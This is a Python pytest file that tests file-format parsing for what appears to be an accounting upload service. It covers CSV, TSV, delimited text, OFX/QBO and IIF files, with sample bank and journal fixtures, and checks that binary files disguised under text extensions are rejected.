    def test_csv_by_format(self):
        """CSV should parse identically to parse_uploaded_file."""
        content = b"name,amount\nAlice,100\nBob,200\n"
        cols1, rows1 = parse_uploaded_file(content, "test.csv")
        cols2, rows2 = parse_uploaded_file_by_format(content, "test.csv")
        assert cols1 == cols2
        assert rows1 == rows2

    def test_xlsx_by_format(self):
        """XLSX should parse identically to parse_uploaded_file."""
        df = pd.DataFrame({"name": ["Alice"], "amount": [100]})
        buf = io.BytesIO()
        df.to_excel(buf, index=False)
        content = buf.getvalue()
        cols1, rows1 = parse_uploaded_file(content, "test.xlsx")
        cols2, rows2 = parse_uploaded_file_by_format(content, "test.xlsx")
        assert cols1 == cols2
        assert rows1 == rows2

    def test_ods_rejected_when_feature_flag_disabled(self):
        """ODS should raise 400 when FORMAT_ODS_ENABLED=false (default)."""
        content = b"some content"
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(content, "data.ods")
        assert exc_info.value.status_code == 400
        assert "disabled" in exc_info.value.detail.lower()

    def test_unknown_extension_falls_back_to_csv(self):
        """Unknown extension should fall back to CSV parsing."""
        content = b"name,amount\nAlice,100\n"
        cols, rows = parse_uploaded_file_by_format(content, "datafile")
        assert cols == ["name", "amount"]
        assert len(rows) == 1

    def test_content_type_hint(self):
        """Content-type hint should help detect format when extension is missing."""
        content = b"name,amount\nAlice,100\n"
        cols, rows = parse_uploaded_file_by_format(content, "datafile", content_type="text/csv")
        assert cols == ["name", "amount"]


# =============================================================================
# SPRINT 421: INTERNAL PARSE FUNCTION TESTS
# =============================================================================


class TestInternalParseFunctions:
    """Tests for decomposed _parse_csv, _parse_excel, _validate_and_convert_df."""

    def test_parse_csv_utf8(self):
        content = b"name,amount\nAlice,100\n"
        df = _parse_csv(content, "test.csv")
        assert len(df) == 1
        assert list(df.columns) == ["name", "amount"]

    def test_parse_csv_latin1_fallback(self):
        content = "name,amount\nCaf\xe9,100\n".encode("latin-1")
        df = _parse_csv(content, "test.csv")
        assert len(df) == 1
        assert "Caf" in df.iloc[0]["name"]

    def test_parse_csv_empty_raises(self):
        with pytest.raises(HTTPException) as exc_info:
            _parse_csv(b"", "test.csv")
        assert exc_info.value.status_code == 400

    def test_parse_excel_valid(self):
        df_orig = pd.DataFrame({"col": [1, 2, 3]})
        buf = io.BytesIO()
        df_orig.to_excel(buf, index=False)
        df = _parse_excel(buf.getvalue(), "test.xlsx")
        assert len(df) == 3

    def test_parse_excel_invalid(self):
        with pytest.raises(HTTPException) as exc_info:
            _parse_excel(b"not excel", "test.xlsx")
        assert exc_info.value.status_code == 400

    def test_validate_and_convert_df_basic(self):
        df = pd.DataFrame({"name": ["Alice", "Bob"], "amount": [100, 200]})
        cols, rows = _validate_and_convert_df(df, max_rows=500_000)
        assert cols == ["name", "amount"]
        assert len(rows) == 2


# =============================================================================
# SPRINT 422: TSV PARSING
# =============================================================================


class TestTsvParsing:
    """Tests for _parse_tsv — tab-separated value parsing."""

    def test_valid_tsv_parsed(self):
        content = b"name\tamount\nAlice\t100\nBob\t200\n"
        df = _parse_tsv(content, "test.tsv")
        assert len(df) == 2
        assert list(df.columns) == ["name", "amount"]

    def test_tsv_utf8_bom(self):
        content = b"\xef\xbb\xbfname\tamount\nAlice\t100\n"
        df = _parse_tsv(content, "test.tsv")
        assert len(df) == 1

    def test_tsv_latin1_fallback(self):
        content = "name\tamount\nCaf\xe9\t100\n".encode("latin-1")
        df = _parse_tsv(content, "test.tsv")
        assert len(df) == 1
        assert "Caf" in df.iloc[0]["name"]

    def test_tsv_empty_raises(self):
        with pytest.raises(HTTPException) as exc_info:
            _parse_tsv(b"", "test.tsv")
        assert exc_info.value.status_code == 400

    def test_tsv_headers_only_raises(self):
        """TSV with headers but no data rows should raise 400 from _validate_and_convert_df."""
        content = b"name\tamount\n"
        df = _parse_tsv(content, "test.tsv")
        with pytest.raises(HTTPException) as exc_info:
            _validate_and_convert_df(df, max_rows=500_000)
        assert exc_info.value.status_code == 400
        assert "no data rows" in exc_info.value.detail.lower()

    def test_tsv_identifier_preservation(self):
        content = b"Account Number\tDebit\tCredit\n1001\t500\t0\n"
        cols, rows = parse_uploaded_file_by_format(content, "test.tsv")
        for row in rows:
            acct = row.get("Account Number")
            assert isinstance(acct, str)
            assert "." not in acct

    def test_tsv_full_pipeline(self):
        """End-to-end: parse_uploaded_file_by_format dispatches to TSV parser."""
        content = b"col1\tcol2\n1\t2\n3\t4\n"
        cols, rows = parse_uploaded_file_by_format(content, "data.tsv")
        assert cols == ["col1", "col2"]
        assert len(rows) == 2


# =============================================================================
# SPRINT 422: TXT DELIMITER DETECTION
# =============================================================================


class TestDelimiterDetection:
    """Tests for _detect_delimiter — text file delimiter auto-detection."""

    def test_detect_tab_delimiter(self):
        content = b"col1\tcol2\n1\t2\n3\t4\n"
        assert _detect_delimiter(content, "test.txt") == "\t"

    def test_detect_comma_delimiter(self):
        content = b"col1,col2\n1,2\n3,4\n"
        assert _detect_delimiter(content, "test.txt") == ","

    def test_detect_pipe_delimiter(self):
        content = b"col1|col2\n1|2\n3|4\n"
        assert _detect_delimiter(content, "test.txt") == "|"

    def test_detect_semicolon_delimiter(self):
        content = b"col1;col2\n1;2\n3;4\n"
        assert _detect_delimiter(content, "test.txt") == ";"

    def test_single_column_rejected(self):
        """Single-column files (no delimiter) should be rejected."""
        content = b"col1\nvalue1\nvalue2\n"
        with pytest.raises(HTTPException) as exc_info:
            _detect_delimiter(content, "test.txt")
        assert exc_info.value.status_code == 400
        assert "delimiter" in exc_info.value.detail.lower()

    def test_single_line_rejected(self):
        """Files with only one line should be rejected."""
        content = b"col1\tcol2"
        with pytest.raises(HTTPException) as exc_info:
            _detect_delimiter(content, "test.txt")
        assert exc_info.value.status_code == 400
        assert "too few lines" in exc_info.value.detail.lower()

    def test_inconsistent_delimiter_rejected(self):
        """Files with no usable delimiter should be rejected."""
        # Each line is a single word — no delimiter candidate produces >1 column
        content = b"hello\nworld\nfoo\nbar\n"
        with pytest.raises(HTTPException) as exc_info:
            _detect_delimiter(content, "test.txt")
        assert exc_info.value.status_code == 400

    def test_latin1_detection(self):
        """Delimiter detection should work with Latin-1 encoded files."""
        content = "col1\tcol2\nCaf\xe9\t100\n".encode("latin-1")
        assert _detect_delimiter(content, "test.txt") == "\t"


# =============================================================================
# SPRINT 422: TXT PARSING
# =============================================================================


class TestTxtParsing:
    """Tests for _parse_txt — plain text file parsing with delimiter detection."""

    def test_tab_delimited_txt(self):
        content = b"name\tamount\nAlice\t100\nBob\t200\n"
        df = _parse_txt(content, "test.txt")
        assert len(df) == 2
        assert list(df.columns) == ["name", "amount"]

    def test_comma_delimited_txt(self):
        content = b"name,amount\nAlice,100\nBob,200\n"
        df = _parse_txt(content, "test.txt")
        assert len(df) == 2
        assert list(df.columns) == ["name", "amount"]

    def test_pipe_delimited_txt(self):
        content = b"name|amount\nAlice|100\nBob|200\n"
        df = _parse_txt(content, "test.txt")
        assert len(df) == 2

    def test_semicolon_delimited_txt(self):
        content = b"name;amount\nAlice;100\nBob;200\n"
        df = _parse_txt(content, "test.txt")
        assert len(df) == 2

    def test_txt_latin1_fallback(self):
        content = "name\tamount\nCaf\xe9\t100\n".encode("latin-1")
        df = _parse_txt(content, "test.txt")
        assert len(df) == 1
        assert "Caf" in df.iloc[0]["name"]

    def test_txt_identifier_preservation(self):
        content = b"Account Number\tDebit\tCredit\n1001\t500\t0\n"
        cols, rows = parse_uploaded_file_by_format(content, "test.txt")
        for row in rows:
            acct = row.get("Account Number")
            assert isinstance(acct, str)
            assert "." not in acct

    def test_txt_full_pipeline(self):
        """End-to-end: parse_uploaded_file_by_format dispatches to TXT parser."""
        content = b"col1\tcol2\n1\t2\n3\t4\n"
        cols, rows = parse_uploaded_file_by_format(content, "data.txt")
        assert cols == ["col1", "col2"]
        assert len(rows) == 2

    def test_txt_row_limit(self):
        """TXT parser should respect the row limit (bounded read, Sprint 993)."""
        lines = "col1\tcol2\n" + "\n".join(f"{i}\t{i}" for i in range(1001))
        content = lines.encode("utf-8")
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(content, "test.txt", max_rows=1000)
        assert exc_info.value.status_code == 400
        assert "more than 1,000 rows" in exc_info.value.detail


# =============================================================================
# SPRINT 422: TSV/TXT MAGIC BYTE GUARD
# =============================================================================


class TestTsvTxtMagicByteGuard:
    """Tests for binary masquerade detection on .tsv and .txt extensions."""

    @pytest.mark.asyncio
    async def test_zip_magic_as_tsv_rejected(self):
        """ZIP content with .tsv extension should be rejected."""
        content = b"PK\x03\x04" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.tsv", "text/tab-separated-values")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_ole_magic_as_txt_rejected(self):
        """OLE content with .txt extension should be rejected."""
        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.txt", "text/plain")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_zip_magic_as_txt_rejected(self):
        """ZIP content with .txt extension should be rejected."""
        content = b"PK\x03\x04" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.txt", "text/plain")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_ole_magic_as_tsv_rejected(self):
        """OLE content with .tsv extension should be rejected."""
        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.tsv", "text/tab-separated-values")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()


# =============================================================================
# SPRINT 422: TSV/TXT INTEGRATION (validate_file_size → parse pipeline)
# =============================================================================


class TestTsvTxtIntegration:
    """Full pipeline integration tests for TSV and TXT file ingestion."""

    @pytest.mark.asyncio
    async def test_tsv_validate_then_parse(self):
        """Full pipeline: validate_file_size → parse_uploaded_file_by_format for .tsv."""
        content = b"name\tamount\nAlice\t100\nBob\t200\n"
        mock_file = make_upload_file(content, "data.tsv", "text/tab-separated-values")
        file_bytes = await validate_file_size(mock_file)
        cols, rows = parse_uploaded_file_by_format(file_bytes, "data.tsv")
        assert cols == ["name", "amount"]
        assert len(rows) == 2

    @pytest.mark.asyncio
    async def test_txt_validate_then_parse(self):
        """Full pipeline: validate_file_size → parse_uploaded_file_by_format for .txt."""
        content = b"name\tamount\nAlice\t100\nBob\t200\n"
        mock_file = make_upload_file(content, "data.txt", "text/plain")
        file_bytes = await validate_file_size(mock_file)
        cols, rows = parse_uploaded_file_by_format(file_bytes, "data.txt")
        assert cols == ["name", "amount"]
        assert len(rows) == 2


# =============================================================================
# SPRINT 423: OFX/QBO PARSING
# =============================================================================

# Minimal SGML OFX fixture for pipeline tests
_SGML_OFX_FIXTURE = b"""\
OFXHEADER:100
DATA:OFXSGML
VERSION:102
SECURITY:NONE
ENCODING:USASCII
CHARSET:1252
COMPRESSION:NONE
OLDFILEUID:NONE
NEWFILEUID:NONE

<OFX>
<SIGNONMSGSRSV1>
<SONRS>
<STATUS><CODE>0<SEVERITY>INFO</STATUS>
<DTSERVER>20240115120000
<LANGUAGE>ENG
</SONRS>
</SIGNONMSGSRSV1>
<BANKMSGSRSV1>
<STMTTRNRS>
<TRNUID>1001
<STATUS><CODE>0<SEVERITY>INFO</STATUS>
<STMTRS>
<CURDEF>USD
<BANKACCTFROM>
<BANKID>021000021
<ACCTID>123456789
<ACCTTYPE>CHECKING
</BANKACCTFROM>
<BANKTRANLIST>
<DTSTART>20240101
<DTEND>20240131
<STMTTRN>
<TRNTYPE>DEBIT
<DTPOSTED>20240115
<TRNAMT>-45.99
<FITID>2024011501
<NAME>GROCERY STORE
</STMTTRN>
<STMTTRN>
<TRNTYPE>CREDIT
<DTPOSTED>20240120
<TRNAMT>3500.00
<FITID>2024012001
<NAME>PAYROLL
</STMTTRN>
</BANKTRANLIST>
<LEDGERBAL>
<BALAMT>12543.21
<DTASOF>20240131
</LEDGERBAL>
</STMTRS>
</STMTTRNRS>
</BANKMSGSRSV1>
</OFX>
"""

_XML_OFX_FIXTURE = b"""\
<?xml version="1.0" encoding="UTF-8"?>
<OFX>
<BANKMSGSRSV1><STMTTRNRS><STMTRS>
<CURDEF>USD</CURDEF>
<BANKTRANLIST>
<DTSTART>20240101</DTSTART><DTEND>20240131</DTEND>
<STMTTRN>
<TRNTYPE>DEBIT</TRNTYPE>
<DTPOSTED>20240110</DTPOSTED>
<TRNAMT>-75.00</TRNAMT>
<FITID>XML001</FITID>
<NAME>UTILITY CO</NAME>
</STMTTRN>
</BANKTRANLIST>
</STMTRS></STMTTRNRS></BANKMSGSRSV1>
</OFX>
"""


class TestOfxParsing:
    """Tests for OFX/QBO parsing through the file format pipeline."""

    def test_sgml_ofx_parsed(self):
        """SGML v1.x OFX should parse via dispatch."""
        cols, rows = parse_uploaded_file_by_format(_SGML_OFX_FIXTURE, "bank.qbo")
        assert "Date" in cols
        assert "Amount" in cols
        assert "Description" in cols
        assert "Reference" in cols
        assert len(rows) == 2

    def test_xml_ofx_parsed(self):
        """XML v2.x OFX should parse via dispatch."""
        cols, rows = parse_uploaded_file_by_format(_XML_OFX_FIXTURE, "bank.ofx")
        assert "Date" in cols
        assert "Amount" in cols
        assert len(rows) == 1

    def test_ofx_column_names_bank_rec_compatible(self):
        """OFX columns should match bank rec column detection patterns."""
        cols, rows = parse_uploaded_file_by_format(_XML_OFX_FIXTURE, "bank.ofx")
        assert cols == ["Date", "Amount", "Description", "Reference", "Type", "Check_Number"]

    def test_ofx_amount_values(self):
        cols, rows = parse_uploaded_file_by_format(_SGML_OFX_FIXTURE, "bank.qbo")
        amounts = [r["Amount"] for r in rows]
        assert -45.99 in amounts
        assert 3500.00 in amounts

    def test_ofx_date_values(self):
        cols, rows = parse_uploaded_file_by_format(_SGML_OFX_FIXTURE, "bank.qbo")
        dates = [r["Date"] for r in rows]
        assert "2024-01-15" in dates
        assert "2024-01-20" in dates

    def test_ofx_empty_file_rejected(self):
        """Empty OFX content should fail."""
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(b"", "empty.qbo")
        assert exc_info.value.status_code == 400

    def test_ofx_no_transactions_rejected(self):
        """OFX with no transactions should fail."""
        content = b'<?xml version="1.0"?><OFX><BANKMSGSRSV1><STMTTRNRS><STMTRS><BANKTRANLIST></BANKTRANLIST></STMTRS></STMTTRNRS></BANKMSGSRSV1></OFX>'
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(content, "no_txn.ofx")
        assert exc_info.value.status_code == 400
        assert "no transactions" in exc_info.value.detail.lower()


class TestOfxMagicByteGuard:
    """Tests for binary masquerade detection on .qbo and .ofx extensions."""

    @pytest.mark.asyncio
    async def test_zip_magic_as_qbo_rejected(self):
        """ZIP content with .qbo extension should be rejected."""
        content = b"PK\x03\x04" + b"\x00" * 100
        mock_file = make_upload_file(content, "bank.qbo", "application/x-ofx")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_ole_magic_as_ofx_rejected(self):
        """OLE content with .ofx extension should be rejected."""
        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "bank.ofx", "application/ofx")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()


class TestOfxExtensionAcceptance:
    """Tests for .qbo and .ofx extension acceptance in validate_file_size."""

    @pytest.mark.asyncio
    async def test_qbo_extension_accepted(self):
        """QBO files should be accepted by validate_file_size."""
        mock_file = make_upload_file(_SGML_OFX_FIXTURE, "bank.qbo", "application/x-ofx")
        result = await validate_file_size(mock_file)
        assert result == _SGML_OFX_FIXTURE

    @pytest.mark.asyncio
    async def test_ofx_extension_accepted(self):
        """OFX files should be accepted by validate_file_size."""
        mock_file = make_upload_file(_XML_OFX_FIXTURE, "bank.ofx", "application/ofx")
        result = await validate_file_size(mock_file)
        assert result == _XML_OFX_FIXTURE

    @pytest.mark.asyncio
    async def test_qbo_octet_stream_accepted(self):
        """QBO with application/octet-stream should be accepted."""
        mock_file = make_upload_file(_SGML_OFX_FIXTURE, "bank.qbo", "application/octet-stream")
        result = await validate_file_size(mock_file)
        assert result == _SGML_OFX_FIXTURE


class TestOfxIntegration:
    """Full pipeline integration tests for OFX file ingestion."""

    @pytest.mark.asyncio
    async def test_qbo_validate_then_parse(self):
        """Full pipeline: validate_file_size → parse_uploaded_file_by_format for .qbo."""
        mock_file = make_upload_file(_SGML_OFX_FIXTURE, "statement.qbo", "application/x-ofx")
        file_bytes = await validate_file_size(mock_file)
        cols, rows = parse_uploaded_file_by_format(file_bytes, "statement.qbo")
        assert "Date" in cols
        assert "Amount" in cols
        assert len(rows) == 2

    @pytest.mark.asyncio
    async def test_ofx_validate_then_parse(self):
        """Full pipeline: validate_file_size → parse_uploaded_file_by_format for .ofx."""
        mock_file = make_upload_file(_XML_OFX_FIXTURE, "statement.ofx", "application/ofx")
        file_bytes = await validate_file_size(mock_file)
        cols, rows = parse_uploaded_file_by_format(file_bytes, "statement.ofx")
        assert "Date" in cols
        assert len(rows) == 1


# =============================================================================
# SPRINT 426: IIF PARSING
# =============================================================================

_MINIMAL_IIF_FIXTURE = b"""\
!TRNS\tTRNSTYPE\tDATE\tACCNT\tAMOUNT\tDOCNUM\tMEMO\tNAME
!SPL\tTRNSTYPE\tDATE\tACCNT\tAMOUNT\tDOCNUM\tMEMO\tNAME
!ENDTRNS
TRNS\tGENERAL JOURNAL\t01/15/2024\tCash\t1000.00\t1001\tJanuary rent\tAcme Corp
SPL\tGENERAL JOURNAL\t01/15/2024\tRent Expense\t-1000.00\t1001\tJanuary rent\tAcme Corp
ENDTRNS
"""

_MULTI_BLOCK_IIF_FIXTURE = b"""\
!TRNS\tTRNSTYPE\tDATE\tACCNT\tAMOUNT\tDOCNUM\tMEMO\tNAME
!SPL\tTRNSTYPE\tDATE\tACCNT\tAMOUNT\tDOCNUM\tMEMO\tNAME
!ENDTRNS
TRNS\tGENERAL JOURNAL\t01/15/2024\tCash\t1000.00\t1001\tJanuary rent\tAcme Corp
SPL\tGENERAL JOURNAL\t01/15/2024\tRent Expense\t-1000.00\t1001\tJanuary rent\tAcme Corp
ENDTRNS
TRNS\tINVOICE\t02/20/2024\tAccounts Receivable\t5000.00\t2001\tFeb invoice\tWidget Co
SPL\tINVOICE\t02/20/2024\tRevenue\t-5000.00\t2001\tFeb invoice\tWidget Co
ENDTRNS
"""


class TestIifParsing:
    """Tests for IIF parsing through the file format pipeline."""

    def test_iif_parsed(self):
        """IIF should parse via dispatch."""
        cols, rows = parse_uploaded_file_by_format(_MINIMAL_IIF_FIXTURE, "data.iif")
        assert "Date" in cols
        assert "Amount" in cols
        assert "Account" in cols
        assert len(rows) == 2

    def test_iif_multi_block(self):
        """Multi-block IIF should parse all transactions."""
        cols, rows = parse_uploaded_file_by_format(_MULTI_BLOCK_IIF_FIXTURE, "data.iif")
        assert len(rows) == 4  # 2 per block * 2 blocks

    def test_iif_column_names(self):
        """IIF columns should include transaction projection fields."""
        cols, rows = parse_uploaded_file_by_format(_MINIMAL_IIF_FIXTURE, "data.iif")
        expected = ["Date", "Account", "Amount", "Description", "Reference", "Type", "Name", "Line_Type", "Block_ID"]
        assert cols == expected

    def test_iif_date_values(self):
        cols, rows = parse_uploaded_file_by_format(_MINIMAL_IIF_FIXTURE, "data.iif")
        dates = [r["Date"] for r in rows]
        assert "2024-01-15" in dates

    def test_iif_amount_values(self):
        cols, rows = parse_uploaded_file_by_format(_MINIMAL_IIF_FIXTURE, "data.iif")
        amounts = [r["Amount"] for r in rows]
        assert 1000.00 in amounts
        assert -1000.00 in amounts

    def test_iif_empty_rejected(self):
        """Empty IIF content should fail."""
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(b"", "empty.iif")
        assert exc_info.value.status_code == 400

    def test_iif_no_transactions_rejected(self):
        """IIF with headers but no data should fail."""
        content = b"!TRNS\tDATE\tACCNT\n!SPL\tDATE\tACCNT\n!ENDTRNS\n"
        with pytest.raises(HTTPException) as exc_info:
            parse_uploaded_file_by_format(content, "no_txn.iif")
        assert exc_info.value.status_code == 400
        assert "no transaction data" in exc_info.value.detail.lower()


class TestIifMagicByteGuard:
    """Tests for binary masquerade detection on .iif extension."""

    @pytest.mark.asyncio
    async def test_zip_magic_as_iif_rejected(self):
        """ZIP content with .iif extension should be rejected."""
        content = b"PK\x03\x04" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.iif", "application/x-iif")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()

    @pytest.mark.asyncio
    async def test_ole_magic_as_iif_rejected(self):
        """OLE content with .iif extension should be rejected."""
        content = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 100
        mock_file = make_upload_file(content, "data.iif", "application/x-iif")
        with pytest.raises(HTTPException) as exc_info:
            await validate_file_size(mock_file)
        assert exc_info.value.status_code == 400
        assert "binary" in exc_info.value.detail.lower()


class TestIifExtensionAcceptance:
    """Tests for .iif extension acceptance in validate_file_size."""

    @pytest.mark.asyncio
    async def test_iif_extension_accepted(self):
        """IIF files should be accepted by validate_file_size."""
        mock_file = make_upload_file(_MINIMAL_IIF_FIXTURE, "data.iif", "application/x-iif")
        result = await validate_file_size(mock_file)
        assert result == _MINIMAL_IIF_FIXTURE

    @pytest.mark.asyncio
    async def test_iif_octet_stream_accepted(self):
        """IIF with application/octet-stream should be accepted."""
        mock_file = make_upload_file(_MINIMAL_IIF_FIXTURE, "data.iif", "application/octet-stream")
        result = await validate_file_size(mock_file)
        assert result == _MINIMAL_IIF_FIXTURE


class TestIifIntegration:
    """Full pipeline integration tests for IIF file ingestion."""

    @pytest.mark.asyncio
    async def test_iif_validate_then_parse(self):
        """Full pipeline: validate_file_size → parse_uploaded_file_by_format for .iif."""
        mock_file = make_upload_file(_MINIMAL_IIF_FIXTURE, "journal.iif", "application/x-iif")
        file_bytes = await validate_file_size(mock_file)
        cols, rows = parse_uploaded_file_by_format(file_bytes, "journal.iif")
        assert "Date" in cols
        assert "Amount" in cols
        assert "Account" in cols
        assert len(rows) == 2
